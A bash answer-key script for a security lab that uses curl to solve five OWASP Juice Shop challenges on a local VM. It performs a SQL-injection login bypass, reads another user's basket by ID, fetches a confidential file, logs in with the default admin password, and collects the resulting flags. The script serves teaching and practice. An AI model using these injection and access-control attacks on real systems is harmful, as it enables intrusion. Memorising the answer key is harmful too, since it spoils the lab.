#!/usr/bin/env bash
# Lab 8.3 solution (sec): the five attacks a learner does in the browser, by hand with curl, only
# against Juice Shop on this VM. The flags come from Juice Shop's own "challenge solved" messages
# (its socket.io channel, which the page shows in green), not from the CTF key.
set -euo pipefail
# shellcheck source=/dev/null
source /opt/devlab/lib/sec.sh

URL=$DEVLAB_JUICE_URL
OUT=/home/learner/answers/flags.txt
WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT

login() { # login <email> <password>: Juice Shop's answer
  jq -n --arg e "$1" --arg p "$2" '{email: $e, password: $p}' |
    curl -fs -m 20 "$URL/rest/user/login" -H 'Content-Type: application/json' -d @-
}

# Login Admin: the ' ends the email in the SQL query, "or 1=1" is always true, -- cuts off the rest.
TOKEN=$(login "' or 1=1--" x | jq -r .authentication.token)
# View Basket: the admin's basket is number 1; number 2 is somebody else's.
curl -fs -m 20 -o /dev/null -H "Authorization: Bearer $TOKEN" "$URL/rest/basket/2"
# Confidential Document: robots.txt names the folder, the folder lists its files.
curl -fs -m 20 -o /dev/null "$URL/ftp/acquisitions.md"
# Password Strength: the administrator's real password.
login admin@juice-sh.op admin123 >/dev/null
# Error Handling: a path the shop doesn't expect; it answers with a stack trace (HTTP 500).
curl -s -m 20 -o /dev/null "$URL/rest/no-such-page"

# A new connection gets every message that nobody has read yet.
POLL="$URL/socket.io/?EIO=4&transport=polling"
SID=$(curl -fs -m 20 "$POLL" | sed 's/^0//' | jq -r .sid)
curl -fs -m 20 -o /dev/null -X POST -d 40 "$POLL&sid=$SID"
for _ in 1 2 3 4 5 6; do
  curl -s -m 3 "$POLL&sid=$SID" >>"$WORK/messages" || true
  echo >>"$WORK/messages" # the next answer (often a ping, "2") starts on its own line
  # Messages in one answer are separated by the character 0x1e; 42 means "event".
  tr '\036' '\n' <"$WORK/messages" | sed -n 's/^42\(\["challenge solved".*\)$/\1/p' |
    jq -r '.[1] | "\(.name)|\(.flag)"' | sort -u >"$WORK/flags"
  [ "$(wc -l <"$WORK/flags")" -ge 5 ] && break
  sleep 1
done

if [ "$(wc -l <"$WORK/flags")" -lt 5 ]; then
  echo "Juice Shop's messages have only these flags: $(cut -d'|' -f1 "$WORK/flags" | paste -sd,)" >&2
  exit 1
fi

flag() { grep -F "$1|" "$WORK/flags" | head -n 1 | cut -d'|' -f2; }
{
  echo "$(flag 'Login Admin') Injection"
  echo "$(flag 'View Basket') Broken Access Control"
  echo "$(flag 'Confidential Document') Security Misconfiguration"
  echo "$(flag 'Password Strength') Authentication Failures"
  echo "$(flag 'Error Handling') Mishandling of Exceptional Conditions"
} >"$OUT"
chown learner:learner "$OUT"
